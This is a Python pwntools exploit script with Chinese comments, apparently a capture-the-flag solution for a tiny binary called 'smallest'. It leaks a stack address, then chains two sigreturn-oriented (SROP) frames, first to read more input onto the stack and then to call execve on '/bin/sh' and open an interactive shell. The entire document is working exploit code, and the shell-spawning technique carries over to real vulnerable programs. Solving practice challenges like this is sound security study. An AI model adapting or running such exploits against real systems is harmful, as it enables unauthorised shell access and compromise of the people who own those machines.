from pwn import *

context.arch = 'amd64'
context.log_level = 'debug'

sh = process('./smallest')

syscall_ret = 0x4000BE
start_addr = 0x4000B0

# ================= 第一阶段：泄露栈地址 =================
payload = p64(start_addr) + p64(start_addr + 3) + p64(start_addr)
sh.send(payload)

# 发送 1 个字节，让 read 返回 1，从而使得接下来执行 write
sh.send(b'\xb3')

# 使用 recvn 强制收满 0x400 字节
leak_data = sh.recvn(0x400)
stack_addr = u64(leak_data[8:16])
log.success('leak stack addr :' + hex(stack_addr))

# ================= 第二阶段：利用 SROP 再次读取 =================
sigframe = SigreturnFrame()
sigframe.rax = constants.SYS_read
sigframe.rdi = 0
sigframe.rsi = stack_addr
sigframe.rdx = 0x400
sigframe.rsp = stack_addr
sigframe.rip = syscall_ret

payload = p64(start_addr) + b'a' * 8 + bytes(sigframe)
sh.send(payload)

# 触发 SROP (设置 rax=15)
sh.send(p64(syscall_ret) + b'b' * 7)

# ================= 第三阶段：利用 SROP 拿 Shell =================
sigframe = SigreturnFrame()
sigframe.rax = constants.SYS_execve
sigframe.rdi = stack_addr + 0x200
sigframe.rsi = stack_addr + 0x208
sigframe.rdx = stack_addr + 0x218
sigframe.rsp = stack_addr
sigframe.rip = syscall_ret

frame_payload = p64(start_addr) + b'b' * 8 + bytes(sigframe)

# 构造envp 和 argv
payload = frame_payload.ljust(0x200, b'\x00') + b'/bin/sh\x00'
payload = payload.ljust(0x208, b'\x00') + p64(stack_addr + 0x200) + p64(0)
payload = payload.ljust(0x218, b'\x00') + p64(0)

sh.send(payload)
# 再次触发 SROP
sh.send(p64(syscall_ret) + b'b' * 7)

sh.interactive()
